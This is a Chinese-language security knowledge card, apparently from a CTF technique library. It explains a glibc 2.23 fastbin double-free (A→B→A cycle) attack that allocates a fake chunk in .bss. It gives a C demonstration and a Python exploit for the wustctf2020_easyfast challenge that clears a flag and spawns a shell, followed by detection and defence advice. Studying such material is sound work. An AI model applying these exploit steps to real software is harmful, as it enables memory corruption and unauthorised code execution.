---
id: binary-pwn-heap-fastbin-dup-bss-chunk-arbitrary-alloc
title: Fastbin Double Free A→B→A 循环链 + fd 改写指向 BSS 假块：连续 malloc 从同一链表取出同一 chunk 直到返回全局地址
type: scenario
domain: binary
path: binary/pwn/heap
technique: fastbin-double-free-cycle-bss-fake-chunk-arbitrary-alloc
aliases:
- Fastbin Double Free
- A→B→A 循环链
- fastbin dup
- bss_chunk
- 任意地址分配
- wustctf2020_easyfast
- UAF 改 fastbin fd
- fastbin attack
tags:
- pwn
- heap
- fastbin
- double-free
- uaf
- arbitrary-alloc
- bss
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V754
  verified_at: '2026-11-14T12:29:38+08:00'
  notes: 已对照原文与全部 9 张图核对：图01 三个 malloc(0x10)；图02 size=0x21；图03 heap/bin 显示 0x20 fastbin 0x602000→0x602020→0x602000 循环且 P 位未清；图04 chunk 结构 P=1；图05 A→B→A 链；图06 fd→bss_chunk；图07 四次 malloc 依次 chunk1_double/chunk2/chunk1/bss_chunk（原文正文『再申请两个堆块』与代码不符，卡内按代码与图修正为继续申请 3 次）；图08 0x50 fastbin 含 0x602080；图09 假块 0x602080、0x602090 值为 1。例题 delete 仅 free 不置空→UAF，exp 走单次 free、fd=0x602080、第二次 add(0x40) 返回 0x602090、edit(3,p64(0)) 清 backdoor 标志，均已注明。glibc 0x23 版本前提为挑战环境（Ubuntu16），非组件受影响版本区间，未设 versions。与 binary-pwn-heap-fastbin-fd-fake-chunk-bss-arbitrary-alloc（单次 free UAF 版本）属不同触发链（本卡核心为 A→B→A 循环链），非同一链，保留两卡。frontmatter 无 sources/source_url（全库惯例）。PoC 未在本机复跑。
---

## 一句话结论

在 glibc 旧版本（无 tcache）的 fastbin 堆题中，对 A、B 两个同尺寸块依次 `free(A)→free(B)→free(A)` 可绕过「只能 free 链表头」的检查，得到 `A→B→A` 的循环空闲链；重新申请出 A 后通过 UAF 把 A 的 `fd` 改写为 .bss 中一个 size 字段落在同一 fastbin 范围的假块地址，随后连续 malloc 会依次返回 A、B、A、假块，最终让 `malloc` 返回全局变量附近的地址，把堆写升级为对 .bss 的受控写（示例把 backdoor 校验标志清零后拿到 shell）。

## 原理

- **fastbin 结构**：fastbin 用单链表维护空闲块，后进先出；被 free 的 fastbin 块 `fd` 指向上一空闲块，且其 `next_chunk` 的 `PREV_INUSE` 位不会被清空（本例 malloc(0x10) 的 chunk size 为 0x21，P=1），因此 fastbin 块不会与相邻块合并。
- **double free 的检查缺口**：旧版 glibc 在 `_int_free` 中只把「正在 free 的块」与当前 fastbin 链表头比较，相同才报 double free。按 `free(A) → free(B) → free(A)` 的顺序，第三次 free A 时链表头已经是 B，检查通过，A 被第二次挂入链表，形成 `A→B→A` 循环（`A.fd=B、B.fd=A`）。
- **循环链带来的效果**：同一块 A 在链表中出现两次，多次 malloc 会重复取出同一块，产生多个指针指向同一块（类型混淆/重叠）。利用步骤是：第一次 malloc 返回 A 后（此时链表头为 B），用 UAF 写把 A 的 `fd` 改成目标假块地址；后续 malloc 依次返回 B、A，再把链表头推进到假块。
- **BSS 假块要求**：`malloc` 返回 `chunk + 0x10`，所以假块头应放在「目标地址 - 0x10」。分配时 glibc 会检查 `fastbin_index(chunksize(victim))` 是否等于当前请求对应的 bin 索引：假块头 +8 处的 size 字段必须落在同一 fastbin 尺寸范围，且 `PREV_INUSE=1`（fastbin 尺寸本身为奇数，天然满足）。本例 .bss 中的 `bss_chunk.size=0x21` 正好匹配 0x10 的申请。
- **完整取出顺序**（示例演示程序）：`free(chunk1); free(chunk2); free(chunk1);` 后链表为 `chunk1→chunk2→chunk1`。第 1 次 `malloc(0x10)` 返回 chunk1，写入 `chunk1.fd = &bss_chunk`；第 2 次返回 chunk2，第 3 次返回 chunk1，第 4 次返回 `bss_chunk+0x10`，即全局结构体内部地址。原文正文说「再陆续申请两个堆块」但按其代码与链表图实际需要继续申请 3 次（依次取出 chunk2、chunk1、bss_chunk），以代码和执行顺序为准。
- **CTF 例题变体**：`wustctf2020_easyfast`（Ubuntu16/glibc 2.23）中 `delete` 只 `free` 一次且不置空指针，`edit` 仍能对已释放块写 8 字节，属于 UAF 改 fd 的单次 free 版本：`fd=0x602080` 后两次 `add(0x40)`，第二次返回 `0x602090`（全局标志 `qword_602090=1` 的地址），再 `edit(3, p64(0))` 把标志清零，调用 backdoor 即执行 `system("/bin/sh")`。原文把该例题归为 double free，但按其代码实际是 UAF+Arbitrary Alloc，double free 部分是前面的演示程序。
- **版本前提**：glibc ≤2.25 无 tcache，fastbin 链表直接可用；2.26+ 默认启用 tcache，需要先填满 tcache 或改打 tcache poisoning；2.32+ 引入 safe-linking，直接写裸 `fd` 会因地址编码校验失败而崩溃。

## 触发条件

- glibc ≤2.25（未引入 tcache；本例 Ubuntu16 = 2.23）。2.26+ 需先处理 tcache，2.32+ 需按 safe-linking 编码 fd。
- 存在 UAF（free 后指针未置空、仍可 edit）或可重复 free 的路径；能申请到与释放块相同的 fastbin 尺寸。
- 目标 .bss/数据段存在一个位置满足：以「目标 - 0x10」为块头时，+8 处的值落在当前 fastbin 尺寸范围（如 `bss_chunk.size=0x21` 对应 0x10 申请；0x50 申请则需 0x50–0x5f 的值）。
- 程序保留菜单式分配/编辑原语，且 .bss 中的目标值被用于权限判断、函数指针或后续读写。

## 利用步骤

1. 确认 libc 版本与堆相关保护；在 gdb 中观察 free 后 fastbin 链表与 chunk 头：`size` 低位 P 仍为 1，`fd` 串成单链表。
2. 申请两个同尺寸 chunk A、B（示例 0x10），依次 `free(A); free(B); free(A)`，确认链表为 `A→B→A`（`bin` 命令可见循环）。
3. `malloc` 一次取回 A，用仍可写的 A 指针把 `fd` 改为 BSS 假块头地址（目标 - 0x10，示例 `&bss_chunk`）。
4. 继续 `malloc`：依次返回 B、A，最后返回假块（`chunk2mem(fake)=fake+0x10`），程序拿到指向 .bss 的指针。
5. 用程序的写功能往该指针写入目标数据（示例：把全局校验标志 `qword_602090` 写成 0）。
6. 触发依赖该 .bss 值的功能（示例 backdoor：标志为 0 时执行 `system("/bin/sh")`）验证危害。
7. 单次 free 的 UAF 变体：free A 后直接 `edit(A, p64(fake))`，再连续 malloc 两次取到假块，效果相同。

## PoC

```c
/* 演示程序（glibc 2.23）：double free 形成 A->B->A，改写 fd 后分配到 bss_chunk */
typedef struct _chunk { long long pre_size, size, fd, bk; } CHUNK;
CHUNK bss_chunk;                      /* bss_chunk.size = 0x21；fake 头在 &bss_chunk */

int main(void) {
    void *chunk1 = malloc(0x10);      /* size 0x21 */
    void *chunk2 = malloc(0x10);
    free(chunk1);
    free(chunk2);
    free(chunk1);                     /* A->B->A，绕过只查链表头的 double free 检查 */
    void *a = malloc(0x10);           /* 取回 chunk1 */
    *(long long *)a = (long long)&bss_chunk;  /* chunk1.fd -> bss 假块 */
    malloc(0x10);                     /* 返回 chunk2 */
    malloc(0x10);                     /* 返回 chunk1 */
    void *b = malloc(0x10);           /* 返回 bss_chunk + 0x10，printf("%p", b) 验证 */
    return 0;
}
```

```python
# wustctf2020_easyfast 变体（glibc 2.23，UAF 改 fd，单次 free）
add(0x40)                 # chunk0，chunk size 0x50
add(0x20)                 # chunk1
delete(0)                 # free(chunk0)，指针未置空
edit(0, p64(0x602080))    # chunk0.fd -> 假块头（目标 0x602090 - 0x10）
add(0x40)                 # 取回 chunk0，链表头变为 0x602080
add(0x40)                 # malloc 返回 0x602090（全局标志 qword_602090=1 的地址）
edit(3, p64(0))           # 把标志清零
backdoor()                # 执行 system("/bin/sh")
```

说明：例题 fake 块头在 0x602080，gdb 中它出现在 0x50 fastbin 链上，说明其 +8 处 size 落在 0x50–0x5f；实际做题必须先用 gdb/逆向确认真实 size 字段，而不是照抄演示程序的 0x21。

## 变体与关联

- **单次 free 的 UAF 版本**：不需要 double free，直接改已释放块的 fd 指向 BSS 假块，见 [[binary-pwn-heap-fastbin-fd-fake-chunk-bss-arbitrary-alloc]]（该卡还覆盖 size=0x7f 的 GOT 假块与 GOT 覆写收尾）。
- **fastbin dup 的实战落点**：delete 压缩指针数组后末槽残留导致的 fastbin dup、打 GOT/environ/栈见 [[binary-pwn-heap-delete-compaction-stale-slot-fastbin-dup]]；打 `__malloc_hook` + one_gadget 见 [[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]。
- **tcache 时代变体**：glibc 2.26+ 先把 tcache 填满再触发 fastbin dup；2.32+ 需按 safe-linking 编码；glibc 2.31 双 free 倒灌 tcache 见 [[binary-pwn-heap-glibc231-fastbin-stash-tcache-freehook-system]]。
- **边界**：假块 size 不在当前 fastbin 范围、或 `PREV_INUSE=0` 会触发 `malloc(): memory corruption (fast)`；伪装的地址未映射可写会在写入时崩溃；PIE/Full RELRO 会使固定 .bss/GOT 地址不可用，需要先泄露或改用其他落点。

## 检测与防御

- **检测**：free 后指针仍可编辑/读取（UAF）；fastbin 链出现指向 .bss/数据段/栈的 fd；反复 free 同一地址但中间插入其他 free 的调用序列；进程报 `double free or corruption (fasttop)`、`malloc(): memory corruption (fast)`；.bss 中权限标志/函数指针在运行期被改写。
- **防御**：free 后立即置空指针、删除/编辑前校验索引与指针有效性；升级 glibc（tcache、safe-linking、更强 double free 检查）；PIE/Full RELRO 保护数据段与 GOT；使用 hardened allocator；菜单式 read/edit 严格限制长度与对象状态。
- **测试侧提醒**：本卡为 CTF/授权环境的堆利用方法，地址、尺寸与 glibc 版本必须按目标二进制重新确认。
